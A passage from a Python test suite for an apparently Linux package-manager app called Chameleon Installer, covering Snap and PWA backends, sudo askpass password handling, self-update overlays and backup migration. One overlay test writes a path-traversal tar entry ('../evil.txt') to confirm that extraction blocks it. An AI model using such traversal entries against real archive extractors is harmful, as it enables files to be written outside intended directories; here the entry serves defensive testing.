        for fh in flake_hits:
            self.assertTrue(fh.icon_url.startswith("https://"), f"Missing flake icon_url for {fh.name}")
            self.assertTrue(fh.homepage_url.startswith("https://"), f"Missing flake homepage_url for {fh.name}")

    def test_default_pkgmgr_tray_forced_self_update_and_snap_backend(self):
        import tempfile
        from chameleon import default_manager as dm
        from chameleon import snap_backend as sb
        from chameleon import shortcut_labels as sl
        from chameleon.models import is_ubuntu_based, get_distro_info

        with tempfile.TemporaryDirectory() as tmp:
            troot = Path(tmp)
            cfg_home = troot / "xdg_config"
            sys_auto = troot / "etc_autostart"
            sys_auto.mkdir(parents=True)
            (sys_auto / "org.kde.discover.notifier.desktop").write_text("[Desktop Entry]\nName=Discover\n", encoding="utf-8")
            (sys_auto / "update-notifier.desktop").write_text("[Desktop Entry]\nName=Update Notifier\n", encoding="utf-8")

            # 1. Default Package Manager MIME registration + Backup + Restore
            ok, _ = dm.set_chameleon_as_default_package_manager(
                enable=True, config_home=cfg_home, backup_file=troot / "prev.json", run_xdg_mime=False
            )
            self.assertTrue(ok)
            st = dm.get_default_manager_status(config_home=cfg_home, system_autostart_dirs=[sys_auto])
            self.assertTrue(st["is_default_pkgmgr"])
            self.assertGreaterEqual(st["registered_mime_count"], 8)

            # 2. Taskbar Tray Autostart + Reversible Native Updater Replacement
            dm.set_replace_native_updater(enable=True, config_home=cfg_home, system_autostart_dirs=[sys_auto])
            st2 = dm.get_default_manager_status(config_home=cfg_home, system_autostart_dirs=[sys_auto])
            self.assertTrue(st2["tray_autostart"])
            self.assertTrue(st2["native_updater_replaced"])
            self.assertIn("org.kde.discover.notifier.desktop", st2["masked_native_updaters"])
            self.assertIn("update-notifier.desktop", st2["masked_native_updaters"])

            dm.set_replace_native_updater(enable=False, config_home=cfg_home, system_autostart_dirs=[sys_auto])
            dm.set_chameleon_as_default_package_manager(
                enable=False, config_home=cfg_home, backup_file=troot / "prev.json", run_xdg_mime=False
            )
            st3 = dm.get_default_manager_status(config_home=cfg_home, system_autostart_dirs=[sys_auto])
            self.assertFalse(st3["is_default_pkgmgr"])
            self.assertEqual(st3["masked_native_updaters"], [])

            # 3. Ubuntu-based auto-default + Complete Hide Toggle for Snap / snapd
            self.assertTrue(is_ubuntu_based({"ID": "ubuntu", "NAME": "Ubuntu"}))
            self.assertTrue(is_ubuntu_based({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}))
            self.assertFalse(is_ubuntu_based({"ID": "cachyos", "ID_LIKE": "arch"}))
            self.assertTrue(sb.should_show_snaps(cfg={"hide_snaps": False, "snap_enabled": None}, ubuntu_override=True, snap_installed_override=False))
            self.assertTrue(sb.should_show_snaps(cfg={"hide_snaps": False, "snap_enabled": None}, ubuntu_override=False, snap_installed_override=True))
            self.assertFalse(sb.should_show_snaps(cfg={"hide_snaps": False, "snap_enabled": None}, ubuntu_override=False, snap_installed_override=False))
            self.assertFalse(sb.should_show_snaps(cfg={"hide_snaps": True, "snap_enabled": True}, ubuntu_override=True, snap_installed_override=True))
            self.assertEqual(sb.build_snap_storefront_shelf("discover", cfg={"hide_snaps": True}), [])

            # 4. Snap 3rd-party backends & custom store URL setup options + command generation
            snap_opts = sb.get_snap_install_options("debian")
            opt_ids = [o["id"] for o in snap_opts]
            self.assertIn("snapd_native", opt_ids)
            self.assertIn("snapd_desktop_glib", opt_ids)
            self.assertIn("custom_store", opt_ids)
            self.assertIn("sideload_squashfs", opt_ids)
            custom_cmd = sb.build_snap_setup_command("custom_store", distro_family="debian", custom_store_url="https://store.example.org")
            self.assertIn("UBUNTU_STORE_URL=https://store.example.org", " ".join(custom_cmd))

            # 5. Snap search extracts real media icons & screenshots (and falls back to origin website icon)
            snap_hits = sb.search_snaps(
                "spotify",
                online_override=[
                    {
                        "name": "spotify",
                        "snap": {
                            "title": "Spotify",
                            "summary": "Music for everyone",
                            "website": "https://www.spotify.com",
                            "publisher": {"display-name": "Spotify", "validation": "verified"},
                            "media": [
                                {"type": "icon", "url": "https://dashboard.snapcraft.io/site_media/appmedia/spotify.png"},
                                {"type": "screenshot", "url": "https://dashboard.snapcraft.io/site_media/appmedia/shot1.png"},
                            ],
                        },
                        "revision": {"version": "1.2.50", "confinement": "strict"},
                    },
                    {
                        "name": "dosbox-x",
                        "snap": {
                            "title": "DOSBox-X",
                            "summary": "DOS emulator",
                            "website": "https://dosbox-x.com",
                            "media": [],
                        },
                    },
                ],
            )
            self.assertEqual(snap_hits[0].icon_url, "https://dashboard.snapcraft.io/site_media/appmedia/spotify.png")
            self.assertEqual(snap_hits[0].screenshots, ["https://dashboard.snapcraft.io/site_media/appmedia/shot1.png"])
            self.assertIn("dosbox-x.com", snap_hits[1].icon_url)

            # 6. SNAP Shortcut Labeling ('ProgramName SNAP') + Restore
            snap_dir = troot / "snap_apps"
            user_apps = troot / "user_apps"
            snap_dir.mkdir()
            user_apps.mkdir()
            (snap_dir / "spotify_spotify.desktop").write_text(
                "[Desktop Entry]\nType=Application\nName=Spotify\nExec=/snap/bin/spotify %U\n",
                encoding="utf-8",
            )
            cands = sl.scan_shortcuts_for_labeling(
                user_apps_dir=user_apps,
                desktop_dir=troot / "no_desk",
                flatpak_export_dirs=[],
                nix_export_dirs=[],
                snap_export_dirs=[snap_dir],
                system_apps_dir=troot / "no_sys",
                is_nixos_override=True,
            )
            self.assertEqual(len(cands), 1)
            self.assertEqual(cands[0].kind, "snap")
            self.assertEqual(cands[0].new_name, "Spotify SNAP")
            sl.apply_shortcut_labels(cands, user_apps_dir=user_apps)
            self.assertIn("Name=Spotify SNAP", (user_apps / "spotify_spotify.desktop").read_text(encoding="utf-8"))
            sl.restore_shortcut_labels(
                user_apps_dir=user_apps,
                desktop_dir=troot / "no_desk",
                flatpak_export_dirs=[],
                nix_export_dirs=[],
                snap_export_dirs=[snap_dir],
                system_apps_dir=troot / "no_sys",
            )
            self.assertFalse((user_apps / "spotify_spotify.desktop").exists())

        # 7. Headless Qt6: SnapSetupDialog, Tray badged icon, and Forced Self-Update auto-restart
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.tray import build_badged_tray_icon, _find_base_icon
        from chameleon.ui import ChameleonMainWindow, SnapSetupDialog

        _app = QApplication.instance() or QApplication([])
        ic = build_badged_tray_icon(_find_base_icon(), count=5, security_urgent=True)
        self.assertFalse(ic.isNull())

        sdlg = SnapSetupDialog(get_distro_info(), pending_pkg_name="Spotify")
        self.assertGreaterEqual(len(sdlg._radios), 4)
        sdlg.close()

        win = ChameleonMainWindow()
        win.cfg["auto_self_update_force"] = True
        win._last_update_mode = "self_update"
        win._on_apply_updates_done(True, "Updated to v0.9.4-BETA-20261226", False)
        self.assertTrue(win._auto_restart_scheduled)
        win.close()

    def test_single_login_env_reset_auth_shim_imos_cli_and_integrated_updater(self):
        import subprocess
        import time as _time
        from chameleon.auth_session import ChameleonAuthSession, SESSION_TTL_SECONDS
        from chameleon import imos_cli

        # 1. Single-session auth uses strict 15-minute AFK timeout & creates 0700 env_reset-proof askpass shim
        self.assertEqual(SESSION_TTL_SECONDS, 15 * 60)
        sess = ChameleonAuthSession()
        with sess._lock:
            sess._secret = "test-session-secret-only-in-ram"
            sess._expires_at = _time.monotonic() + SESSION_TTL_SECONDS
            sess._start_server_locked()
        try:
            self.assertTrue(sess.is_unlocked())
            self.assertIsNotNone(sess._shim_path)
            self.assertTrue(sess._shim_path.is_file())
            # Verify the shim on disk NEVER contains the password (only socket path & token!)
            shim_src = sess._shim_path.read_text(encoding="utf-8")
            self.assertNotIn("test-session-secret-only-in-ram", shim_src)
            self.assertIn("AF_UNIX", shim_src)
            # Execute the shim with a COMPLETELY WIPED environment (simulating sudo env_reset!)
            res = subprocess.run(
                [str(sess._shim_path)],
                env={"PATH": "/usr/bin:/bin"},
                capture_output=True,
                text=True,
                timeout=5,
            )
            self.assertEqual(res.returncode, 0)
            self.assertEqual(res.stdout.strip(), "test-session-secret-only-in-ram")
            # build_env points SUDO_ASKPASS straight to the env_reset-proof shim
            benv = sess.build_env("/usr/bin/chameleon-askpass")
            self.assertEqual(benv["SUDO_ASKPASS"], str(sess._shim_path))
        finally:
            shim_p = sess._shim_path
            sess.lock()
            self.assertFalse(sess.is_unlocked())
            if shim_p is not None:
                self.assertFalse(shim_p.exists())

        # 2. Cross-distro imos CLI wrapper help & active sources work cleanly on any distro
        self.assertEqual(imos_cli.main(["--help"]), 0)
        srcs = imos_cli._active_sources("all")
        self.assertIn("flatpak", srcs)
        self.assertIn("appimage", srcs)

        # 3. Integrated System Updater UI card & TUI terminal launcher exist in ChameleonMainWindow
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import ChameleonMainWindow

        _app = QApplication.instance() or QApplication([])
        win = ChameleonMainWindow()
        self.assertTrue(hasattr(win, "sys_upd_card"))
        self.assertIn("Package manager", win._detect_pkg_manager_lock())
        win.close()

    def test_pwa_helium_librewolf_backend_and_taskbar_swap(self):
        import tempfile
        from chameleon import pwa_backend as pb
        from chameleon import default_manager as dm

        # 1. Curated localized PWA catalog covers all 4 categories with origin icons
        cat = pb.load_pwa_catalog(allow_remote=False)
        self.assertGreaterEqual(len(cat), 35)
        cats_seen = {e["category"] for e in cat}
        self.assertTrue({"create", "play", "work", "develop"}.issubset(cats_seen))
        for sec in ("discover", "create", "play", "work", "develop"):
            shelf = pb.build_pwa_storefront_shelf(sec)
            self.assertGreaterEqual(len(shelf), 5)
            for it in shelf:
                self.assertEqual(it.source_type, "pwa")
                self.assertTrue(it.icon_url.startswith("https://"))

        # Search curated + direct URL PWA
        hits = pb.search_pwas("photopea")
        self.assertTrue(any(h.install_ref == "photopea" for h in hits))
        url_hits = pb.search_pwas("https://excalidraw.com/")
        self.assertTrue(any(h.homepage_url == "https://excalidraw.com/" for h in url_hits))

        with tempfile.TemporaryDirectory() as tmp:
            troot = Path(tmp)
            pwa_root = troot / "pwas"
            apps_dir = troot / "apps"

            # 2. Helium isolated standalone PWA install + desktop label + clean uninstall
            ok_h, _ = pb.install_pwa(
                name="Photopea",
                url="https://www.photopea.com/",
                backend="helium",
                category="create",
                data_dir=pwa_root,
                user_apps_dir=apps_dir,
                exec_cmd_override=["/usr/bin/helium"],
            )
            self.assertTrue(ok_h)
            df_h = apps_dir / "chameleon-pwa-photopea.desktop"
            self.assertTrue(df_h.is_file())
            txt_h = df_h.read_text(encoding="utf-8")
            self.assertIn("Name=Photopea PWA", txt_h)
            self.assertIn("--disable-extensions", txt_h)
            self.assertIn("--app=https://www.photopea.com/", txt_h)
            self.assertIn("--user-data-dir=", txt_h)

            # 3. LibreWolf isolated chromeless SSB PWA install + userChrome.css + uninstall
            ok_l, _ = pb.install_pwa(
                name="Proton Mail",
                url="https://mail.proton.me/",
                backend="librewolf",
                category="work",
                data_dir=pwa_root,
                user_apps_dir=apps_dir,
                exec_cmd_override=["/usr/bin/librewolf"],
            )
            self.assertTrue(ok_l)
            df_l = apps_dir / "chameleon-pwa-proton-mail.desktop"
            self.assertTrue(df_l.is_file())
            txt_l = df_l.read_text(encoding="utf-8")
            self.assertIn("Name=Proton Mail PWA", txt_l)
            self.assertIn("--no-remote", txt_l)
            self.assertTrue((pwa_root / "profiles" / "librewolf" / "proton-mail" / "chrome" / "userChrome.css").is_file())
            lw_ujs = (pwa_root / "profiles" / "librewolf" / "proton-mail" / "user.js").read_text(encoding="utf-8")
            self.assertIn("runOncePerModification.extensionsInstall", lw_ujs)
            self.assertIn("sponsorblock", lw_ujs)

            inst = pb.list_installed_pwas(data_dir=pwa_root)
            self.assertEqual(len(inst), 2)
            ok_rm, _ = pb.remove_pwa("photopea", data_dir=pwa_root, user_apps_dir=apps_dir)
            self.assertTrue(ok_rm)
            self.assertFalse(df_h.exists())

            # 4. ImagineOS / openSUSE Myrlyn & Bazaar -> Chameleon taskbar/favorites swap
            cfg_home = troot / "xdg_cfg"
            cfg_home.mkdir()
            rc_file = cfg_home / "plasma-org.kde.plasma.desktop-appletsrc"
            rc_file.write_text(
                "[Containments][2][Applets][3][Configuration][General]\n"
                "favorites=org.kde.dolphin.desktop,myrlyn-sudo.desktop,org.opensuse.myrlyn.desktop,io.github.kolunmi.Bazaar.desktop,imagineos-updater.desktop\n"
                "launchers=applications:org.kde.dolphin.desktop,file:///usr/share/applications/myrlyn-sudo.desktop,file:///var/lib/flatpak/exports/share/applications/io.github.kolunmi.Bazaar.desktop\n"
                "launcherUrls=file:///usr/share/applications/myrlyn.desktop,file:///usr/share/applications/org.kde.dolphin.desktop\n",
                encoding="utf-8",
            )
            ok_sw, _ = dm.swap_myrlyn_bazaar_shortcuts_to_chameleon(config_home=cfg_home, reload_plasma=False)
            self.assertTrue(ok_sw)
            swapped = rc_file.read_text(encoding="utf-8")
            self.assertNotIn("myrlyn-sudo.desktop", swapped)
            self.assertNotIn("org.opensuse.myrlyn.desktop", swapped)
            self.assertNotIn("myrlyn.desktop", swapped)
            self.assertNotIn("io.github.kolunmi.Bazaar.desktop", swapped)
            self.assertIn("chameleon-installer.desktop", swapped)
            self.assertIn("applications:chameleon-installer.desktop", swapped)
            self.assertTrue((cfg_home / "plasma-org.kde.plasma.desktop-appletsrc.bak-chameleon").is_file())

        # 5. Headless Qt6 PwaInstallDialog renders cleanly
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import PwaInstallDialog

        _app = QApplication.instance() or QApplication([])
        pdlg = PwaInstallDialog(default_name="Photopea", default_url="https://www.photopea.com/")
        self.assertEqual(len(pdlg._radios), 2)
        pdlg.close()

    def test_single_instance_guard_and_tray_toasts(self):
        import threading
        import time
        from chameleon.single_instance import SingleInstanceGuard
        from chameleon.tray import ChameleonTrayController, build_desktop_toast_command

        with tempfile.TemporaryDirectory() as tmp:
            rt = Path(tmp) / "rt"
            g1 = SingleInstanceGuard("chameleon-test", runtime_dir=rt)
            self.assertTrue(g1.acquire())

            received: list[list[str]] = []

            def _poll_loop():
                deadline = time.time() + 2.0
                while time.time() < deadline and not received:
                    g1.poll_once(lambda a: received.append(a))
                    time.sleep(0.02)

            t = threading.Thread(target=_poll_loop, daemon=True)
            t.start()

            # Second instance MUST be blocked and forward its args over Unix socket IPC
            g2 = SingleInstanceGuard("chameleon-test", runtime_dir=rt)
            self.assertFalse(g2.acquire(forward_args=["--updates", "--auto-update"]))
            t.join(timeout=2.5)
            self.assertEqual(received, [["--updates", "--auto-update"]])

            # Releasing primary lock allows a restarted instance to acquire cleanly
            g1.release()
            g3 = SingleInstanceGuard("chameleon-test", runtime_dir=rt)
            self.assertTrue(g3.acquire())
            g3.release()

        # Verify notify-send desktop toast command generation (with interactive actions & urgency)
        cmd = build_desktop_toast_command(
            title="Chameleon Installer — 3 Update(s) Available",
            body="firefox, mesa, vlc",
            urgency="critical",
            timeout_ms=12000,
            actions=[("updates", "Review & Update"), ("now", "Update All Now")],
            notify_send_bin="/usr/bin/notify-send",
            supports_actions=True,
        )
        self.assertIsNotNone(cmd)
        self.assertIn("--wait", cmd)
        self.assertIn("updates=Review & Update", cmd)
        self.assertIn("now=Update All Now", cmd)
        self.assertIn("critical", cmd)

        # Verify headless tray toast scheduling (initial notify, suppress duplicate, remind after cooldown, manual always)
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication

        app = QApplication.instance() or QApplication([])
        ctrl = ChameleonTrayController(app)
        now = 1_700_000_000.0
        self.assertTrue(ctrl.should_send_update_toast(3, False, manual=False, now=now))
        ctrl.last_notified_count = 3
        ctrl.last_toast_ts = now
        self.assertFalse(ctrl.should_send_update_toast(3, False, manual=False, now=now + 600))
        self.assertTrue(ctrl.should_send_update_toast(4, False, manual=False, now=now + 600))
        self.assertTrue(ctrl.should_send_update_toast(3, True, manual=False, now=now + 600))
        self.assertTrue(ctrl.should_send_update_toast(3, False, manual=False, now=now + 5 * 3600))
        self.assertTrue(ctrl.should_send_update_toast(0, False, manual=True, now=now + 60))

    def test_immutable_detection_user_overlay_and_auth_handoff(self):
        import io
        import tarfile
        import time
        from chameleon.auth_session import ChameleonAuthSession
        from chameleon.models import detect_immutable_environment
        from chameleon.self_update import (
            install_user_overlay_from_tarball,
            prune_superseded_user_overlay,
            select_release_asset_for_distro,
        )

        # 1. Cross-distro immutable OS detection
        ro_mounts = "/dev/nvme0n1p2 / btrfs ro,relatime 0 0\n"
        rw_mounts = "/dev/nvme0n1p2 / btrfs rw,relatime 0 0\n"
        self.assertTrue(detect_immutable_environment({"ID": "steamos", "PRETTY_NAME": "SteamOS"}, ro_mounts)["is_immutable"])
        self.assertTrue(detect_immutable_environment({"ID": "vanilla", "PRETTY_NAME": "Vanilla OS"}, rw_mounts)["is_immutable"])
        self.assertTrue(detect_immutable_environment({"ID": "endless", "PRETTY_NAME": "Endless OS"}, rw_mounts)["is_immutable"])
        self.assertTrue(detect_immutable_environment({"ID": "arch", "PRETTY_NAME": "Custom RO"}, ro_mounts)["is_immutable"])
        self.assertFalse(detect_immutable_environment({"ID": "cachyos", "PRETTY_NAME": "CachyOS"}, rw_mounts)["is_immutable"])

        # 2. Asset selection chooses user_overlay tarball on immutable distros (all families except nixos flake)
        fake_assets = [
            {"name": "imagineos-chameleon-0.9.8.20261226-1.noarch.rpm", "url": "https://ex/suse.rpm"},
            {"name": "chameleon-installer-fedora-0.9.8.20261226-1.noarch.rpm", "url": "https://ex/fed.rpm"},
            {"name": "chameleon-installer_0.9.8~beta.20261226-1_all.deb", "url": "https://ex/deb.deb"},
            {"name": "chameleon-installer-0.9.8_beta20261226.tar.gz", "url": "https://ex/uni.tar.gz"},
            {"name": "chameleon-installer-nixos-flake-0.9.8-BETA-20261226.tar.gz", "url": "https://ex/nix.tar.gz"},
            {"name": "SHA256SUMS.txt", "url": "https://ex/SHA256SUMS.txt"},
        ]
        a_imm, k_imm, _ = select_release_asset_for_distro(fake_assets, "opensuse", immutable=True)
        self.assertEqual(k_imm, "user_overlay")
        self.assertEqual(a_imm["name"], "chameleon-installer-0.9.8_beta20261226.tar.gz")
        a_fed_imm, k_fed_imm, _ = select_release_asset_for_distro(fake_assets, "fedora", immutable=True)
        self.assertEqual(k_fed_imm, "user_overlay")
        a_mut, k_mut, _ = select_release_asset_for_distro(fake_assets, "opensuse", immutable=False)
        self.assertEqual(k_mut, "opensuse_rpm")

        # 3. User-space overlay extraction + traversal protection + superseded pruning
        with tempfile.TemporaryDirectory() as tmp:
            troot = Path(tmp)
            tar_p = troot / "chameleon-installer-0.9.8_beta20261226.tar.gz"
            with tarfile.open(tar_p, "w:gz") as tf:
                init_bytes = b'__version__ = "0.9.8-BETA-20261226"\n__app_name__ = "Chameleon Installer"\n'
                ti = tarfile.TarInfo("chameleon-installer-0.9.8_beta20261226/chameleon/__init__.py")
                ti.size = len(init_bytes)
                tf.addfile(ti, io.BytesIO(init_bytes))
                bad = tarfile.TarInfo("chameleon-installer-0.9.8_beta20261226/../evil.txt")
                bad.size = 4
                tf.addfile(bad, io.BytesIO(b"nope"))

            ov_dir = troot / "user-lib" / "overlay"
            ok_ov, _ = install_user_overlay_from_tarball(tar_p, overlay_dir=ov_dir)
            self.assertTrue(ok_ov)
            self.assertTrue((ov_dir / "chameleon" / "__init__.py").is_file())
            self.assertFalse((troot / "user-lib" / "evil.txt").exists())

            # System version older -> keep overlay; system version >= overlay -> prune automatically
            sys_lib = troot / "sys-lib"
            (sys_lib / "chameleon").mkdir(parents=True)
            (sys_lib / "chameleon" / "__init__.py").write_text('__version__ = "0.9.7-BETA-20261226"\n', encoding="utf-8")
            self.assertFalse(prune_superseded_user_overlay(system_lib_dir=sys_lib, overlay_dir=ov_dir))
            self.assertTrue(ov_dir.exists())

            (sys_lib / "chameleon" / "__init__.py").write_text('__version__ = "0.9.8-BETA-20261226"\n', encoding="utf-8")
            self.assertTrue(prune_superseded_user_overlay(system_lib_dir=sys_lib, overlay_dir=ov_dir))
            self.assertFalse(ov_dir.exists())

        # 4. Encrypted one-time restart auth handoff preserves RAM password across auto-restart
        s1 = ChameleonAuthSession()
        s1._secret = "super-secret-session-pass"
        s1._expires_at = time.monotonic() + 600
        env_ho = s1.export_restart_handoff()
        self.assertIn("CHAMELEON_AUTH_HANDOFF_PATH", env_ho)
        self.assertIn("CHAMELEON_AUTH_HANDOFF_KEY", env_ho)
        ho_file = Path(env_ho["CHAMELEON_AUTH_HANDOFF_PATH"])
        self.assertTrue(ho_file.is_file())
        self.assertNotIn(b"super-secret-session-pass", ho_file.read_bytes())

        os.environ.update(env_ho)
        s2 = ChameleonAuthSession()
        self.assertTrue(s2.import_restart_handoff())
        self.assertFalse(ho_file.exists())  # Immediately unlinked on read
        self.assertEqual(s2.get_secret_for_stdin(), "super-secret-session-pass")
        s2.lock()

    def test_cross_machine_backup_migration_and_import(self):
        from chameleon.backup_migration import (
            MIGRATION_CAVEATS,
            BackupOptions,
            ImportOptions,
            export_migration_bundle,
            import_migration_bundle,
            inspect_migration_bundle,
            is_hardware_or_base_pkg,
            map_native_package_for_target,
            verify_bundle_checksums,
        )

        # 1. Hardware driver exclusion & cross-distro package mapping
        self.assertTrue(is_hardware_or_base_pkg("nvidia-driver-G06"))
        self.assertTrue(is_hardware_or_base_pkg("kernel-default"))
        self.assertTrue(is_hardware_or_base_pkg("broadcom-wl-kmp-default"))
        self.assertTrue(is_hardware_or_base_pkg("libssl3"))
        self.assertFalse(is_hardware_or_base_pkg("blender"))
        self.assertFalse(is_hardware_or_base_pkg("fastfetch"))

        self.assertEqual(map_native_package_for_target("MozillaFirefox", "opensuse", "arch"), "firefox")
        self.assertEqual(map_native_package_for_target("fd-find", "debian", "opensuse"), "fd")
        self.assertEqual(map_native_package_for_target("libreoffice-fresh", "arch", "fedora"), "libreoffice")
        self.assertGreaterEqual(len(MIGRATION_CAVEATS), 6)

        # 2. Full round-trip export -> inspect -> SHA-256 verify -> safe non-destructive import
        with tempfile.TemporaryDirectory() as tmp:
            troot = Path(tmp)
            src_home = troot / "src_home"
            src_cfg = troot / "src_chameleon_cfg"
            src_cfg.mkdir(parents=True)
            (src_cfg / "config.json").write_text('{"theme_mode": "imagineos_purple"}\n', encoding="utf-8")

            # Fake Flatpak data (including a Cache dir that MUST be excluded)
            fp_data = src_home / ".var" / "app" / "org.mozilla.firefox" / "config"
            fp_data.mkdir(parents=True)
            (fp_data / "prefs.js").write_text("user_pref('test', true);\n", encoding="utf-8")
            fp_cache = src_home / ".var" / "app" / "org.mozilla.firefox" / "Cache"
            fp_cache.mkdir(parents=True)
            (fp_cache / "junk.bin").write_bytes(b"0" * 1024)

            # Fake AppImage binary
            ai_file = src_home / "Applications" / "Obsidian.AppImage"
            ai_file.parent.mkdir(parents=True)
            ai_file.write_bytes(b"ELF-FAKE-APPIMAGE")

            # Fake PWA profile
            pwa_prof = src_home / ".local" / "share" / "chameleon-installer" / "pwas" / "profiles" / "helium" / "photopea"
            pwa_prof.mkdir(parents=True)
            (pwa_prof / "Preferences").write_text('{"theme":"dark"}', encoding="utf-8")

            # Fake ~/.config/myapp
            app_cfg = src_home / ".config" / "myapp"
            app_cfg.mkdir(parents=True)
            (app_cfg / "settings.ini").write_text("color=purple\n", encoding="utf-8")

            inv = {
                "source_host": "imagineos-23bc",
                "source_distro": "ImagineOS Rolling",
                "source_family": "opensuse",
                "source_arch": "aarch64",  # Simulate cross-arch inspection warning on x86_64
                "source_immutable": False,
                "flatpak_remotes": [{"name": "flathub", "url": "https://flathub.org/repo/flathub.flatpakrepo", "scope": "user"}],
                "flatpaks": [{"id": "org.mozilla.firefox", "name": "Firefox", "remote": "flathub", "scope": "user", "data_bytes": 32}],
                "appimages": [{"name": "Obsidian", "path": str(ai_file), "filename": "Obsidian.AppImage", "repo": "obsidianmd/obsidian-releases", "size_bytes": 17}],
                "pwas": [{"slug": "photopea", "name": "Photopea", "url": "https://www.photopea.com/", "backend": "helium", "category": "create", "profile_dir": str(pwa_prof), "profile_bytes": 16}],
                "nix_sources": ["nur"],
                "nix_packages": [{"name": "ripgrep", "install_ref": "nixpkgs#ripgrep"}],
                "snaps": [{"name": "spotify", "classic": False}],
                "native_packages": ["blender", "fastfetch"],
                "community_packages": [],
                "app_configs": [{"name": "myapp", "path": str(app_cfg), "size_bytes": 13}],
            }

            bundle = troot / "out" / "chameleon-backup-test.tar.gz"
            ok_e, _, meta_e = export_migration_bundle(
                bundle,
                inventory=inv,
                options=BackupOptions(include_app_configs=True),
                home_dir=src_home,
                config_dir=src_cfg,
            )
            self.assertTrue(ok_e)
            self.assertTrue(bundle.is_file())
            self.assertEqual(meta_e["bundled"]["appimage_binaries"], 1)
            self.assertEqual(meta_e["bundled"]["flatpak_data_files"], 1)  # Cache/ excluded!

            ok_i, _, info_i = inspect_migration_bundle(bundle)
            self.assertTrue(ok_i)
            self.assertTrue(info_i["has_checksums"])
            self.assertTrue(info_i["has_appimage_binaries"])
            self.assertTrue(info_i["has_pwa_profiles"])
            self.assertTrue(info_i["has_app_configs"])
            self.assertTrue(any("architecture differs" in w.lower() for w in info_i["warnings"]))

            ok_cs, _ = verify_bundle_checksums(bundle)
            self.assertTrue(ok_cs)

            # Dry-run import verifies cleanly without mutating target
            rep_dry = import_migration_bundle(bundle, options=ImportOptions(dry_run=True))
            self.assertTrue(rep_dry.ok)
            self.assertIn("Dry-run verified", rep_dry.summary)

            # Safe non-destructive config + settings import on target home (backs up pre-existing file!)
            dst_home = troot / "dst_home"
            dst_cfg = troot / "dst_chameleon_cfg"
            existing_app_cfg = dst_home / ".config" / "myapp"
            existing_app_cfg.mkdir(parents=True)
            (existing_app_cfg / "settings.ini").write_text("color=old\n", encoding="utf-8")

            rep_cfg = import_migration_bundle(
                bundle,
                options=ImportOptions(
                    restore_flatpaks=False,
                    restore_appimages=False,
                    restore_pwas=False,
                    restore_nix=False,
                    restore_snaps=False,
                    restore_native=False,
                    restore_app_configs=True,
                    restore_chameleon_settings=True,
                ),
                home_dir=dst_home,
                config_dir=dst_cfg,
            )
            self.assertTrue(rep_cfg.ok)
            self.assertEqual(rep_cfg.installed["app_configs"], 1)
            self.assertEqual((existing_app_cfg / "settings.ini").read_text(encoding="utf-8"), "color=purple\n")
            self.assertTrue((dst_home / ".config" / "myapp.pre-chameleon-import.bak" / "settings.ini").is_file())
            self.assertTrue((dst_cfg / "config.json").is_file())

        # 3. Headless Qt6 BackupMigrationDialog renders all 3 tabs cleanly
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import BackupMigrationDialog

        _app = QApplication.instance() or QApplication([])
        bdlg = BackupMigrationDialog()
        self.assertEqual(bdlg.tabs.count(), 3)
        bdlg.close()



class TestAppImageNoTruncation(unittest.TestCase):
    """Regression suite guaranteeing Chameleon & imos-appimage NEVER truncate AppImages."""

    @staticmethod
    def _build_synthetic_appimage(
        upd_info: bytes = b"gh-releases-zsync|invoke-ai|InvokeAI|latest|Invoke-*x86_64.AppImage.zsync",
        payload_size: int = 262144,
    ) -> bytes:
        import struct

        # Layout:
        #   0..63       : Elf64_Ehdr (64 bytes)
        #   64..127     : .shstrtab (64 bytes)
        #   128..1151   : .upd_info (1024 bytes)
        #   1152..1343  : 3 x Elf64_Shdr (192 bytes) -> elf_end = 1344
        #   1344..      : appended SquashFS payload ("hsqs" + bytes)
        shstrtab = b"\x00.shstrtab\x00.upd_info\x00"
        shstrtab = shstrtab.ljust(64, b"\x00")
        upd_sec = (upd_info + b"\x00").ljust(1024, b"\x00")

        shoff = 64 + len(shstrtab) + len(upd_sec)
        assert shoff == 1152

        e_ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"AI\x02" + b"\x00" * 5
        ehdr = struct.pack(
            "<16sHHIQQQIHHHHHH",
            e_ident,
            2,       # ET_EXEC
            62,      # EM_X86_64
            1,       # EV_CURRENT
            0,       # e_entry
            0,       # e_phoff
            shoff,   # e_shoff
            0,       # e_flags
            64,      # e_ehsize
            0,       # e_phentsize
            0,       # e_phnum
            64,      # e_shentsize
            3,       # e_shnum
            1,       # e_shstrndx
        )
        # Section 0: SHT_NULL
        sh0 = struct.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
        # Section 1: .shstrtab (name offset 1, SHT_STRTAB=3)
        sh1 = struct.pack("<IIQQQQIIQQ", 1, 3, 0, 0, 64, len(shstrtab), 0, 0, 1, 0)
        # Section 2: .upd_info (name offset 11, SHT_PROGBITS=1)
        sh2 = struct.pack("<IIQQQQIIQQ", 11, 1, 0, 0, 128, len(upd_sec), 0, 0, 1, 0)

        elf_stub = ehdr + shstrtab + upd_sec + sh0 + sh1 + sh2
        if payload_size <= 0:
            return elf_stub
        payload = b"hsqs" + (b"\x5a\xa5\x13\x37" * ((payload_size - 4) // 4 + 1))[: payload_size - 4]
        return elf_stub + payload

    def test_no_objcopy_invocation_anywhere(self):
        repo_root = Path(__file__).resolve().parents[2]
        targets = [
            repo_root / "chameleon-installer" / "chameleon" / "appimage_engine.py",
            repo_root / "generate-branding.sh",
            repo_root / "kiwi-desc" / "root" / "usr" / "bin" / "imos-appimage",
        ]
        for path in targets:
            if not path.is_file():
                continue
            txt = path.read_text(encoding="utf-8")
            self.assertNotIn('"objcopy"', txt, f"Dangerous objcopy call found in {path}")
            self.assertNotIn("'objcopy'", txt, f"Dangerous objcopy call found in {path}")
            self.assertNotIn("--dump-section", txt.replace("`objcopy --dump-section`", ""), f"--dump-section found in {path}")

    def test_read_embedded_upd_info_reads_elf64_and_never_mutates(self):
        import hashlib
        from chameleon import appimage_engine as ae

        with tempfile.TemporaryDirectory() as td:
